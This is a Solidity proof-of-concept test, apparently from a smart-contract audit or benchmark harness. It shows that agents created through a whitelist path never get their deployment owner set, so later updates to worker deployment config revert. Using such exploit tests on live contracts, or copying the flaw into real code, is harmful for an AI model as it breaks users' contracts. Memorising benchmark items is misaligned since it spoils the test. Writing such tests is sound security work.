// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_293_L06_r1 is ExhibitHarness {
    MockERC721 nft;
    address user;
    address worker;

    function _setup() private {
        uint256 pk = 0xB0B;
        user = vm.addr(pk);
        worker = address(0x1234);

        nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        nft.mint(user, 1);

        blueprint.addWhitelistAddress(user);
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 0);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _setup();

        vm.prank(user);
        bytes32 requestID = blueprint.createAgentWithWhitelistUsers(
            projectId, "proposal", address(0), "url", 1
        );

        vm.prank(worker);
        blueprint.submitDeploymentRequest(projectId, requestID);

        vm.prank(user);
        (bool ok,) = address(blueprint).call(
            abi.encodeWithSignature(
                "updateWorkerDeploymentConfig(address,bytes32,bytes32,string)",
                address(mockToken), projectId, requestID, "newconfig"
            )
        );
        // Harmful outcome: update should revert due to unset deploymentOwners.
        assertFalse(ok, "update succeeded; deploymentOwners was set");
    }
}
